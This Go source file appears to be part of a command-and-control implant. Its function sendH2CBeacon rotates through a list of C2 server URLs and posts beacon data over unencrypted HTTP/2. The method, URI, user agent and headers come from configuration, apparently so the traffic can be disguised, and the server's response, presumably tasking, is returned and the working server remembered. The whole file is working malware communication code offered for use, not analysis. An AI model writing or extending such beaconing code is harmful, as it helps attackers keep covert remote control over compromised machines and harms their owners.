//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"bytes"
	"fmt"
	"net/http"
	"strings"
	"time"
)

var h2cTransport = h2cTransportNew()

var h2cClient = &http.Client{
	Transport: h2cTransport,
	Timeout:   30 * time.Second,
}

func sendH2CBeacon(body []byte) []byte {
	startIdx := int(currentC2Idx.Load())
	urls := c2URLsSnapshot()
	for i := 0; i < len(urls); i++ {
		idx := (startIdx + i) % len(urls)
		c2URL := urls[idx]

		if !strings.HasPrefix(c2URL, "h2c://") {
			continue
		}

		httpURL := "http://" + strings.TrimPrefix(c2URL, "h2c://")

		method := getActiveBeaconMethodFromConfig()
		if method == "" {
			method = "POST"
		}
		req, err := http.NewRequest(method, httpURL+getActiveBeaconURIFromConfig(), bytes.NewReader(body))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("User-Agent", getActiveUserAgentFromConfig())
		for k, v := range getActiveHeaders() {
			if strings.EqualFold(k, "Content-Type") || strings.EqualFold(k, "User-Agent") {
				continue
			}
			req.Header.Set(k, v)
		}

		// h2cTransport speaks HTTP/2 prior knowledge over plain TCP for
		// http:// URLs (UnencryptedHTTP2 protocol), so no HTTP/1.1 Upgrade
		// headers are needed or honored.

		resp, err := h2cClient.Do(req)
		if err != nil {
			if Debug {
				fmt.Printf("[!] H2C beacon to %s failed: %v\n", c2URL, err)
			}
			continue
		}
		defer resp.Body.Close()

		if resp.StatusCode != 200 {
			if Debug {
				fmt.Printf("[!] H2C %s returned %d\n", c2URL, resp.StatusCode)
			}
			continue
		}

		data, err := readBoundedBeaconResponse(resp.Body)
		if err != nil {
			continue
		}
		currentC2Idx.Store(int32(idx))
		if Debug {
			fmt.Printf("[+] H2C Beacon OK from %s, response %d bytes\n", c2URL, len(data))
		}
		return data
	}
	return nil
}
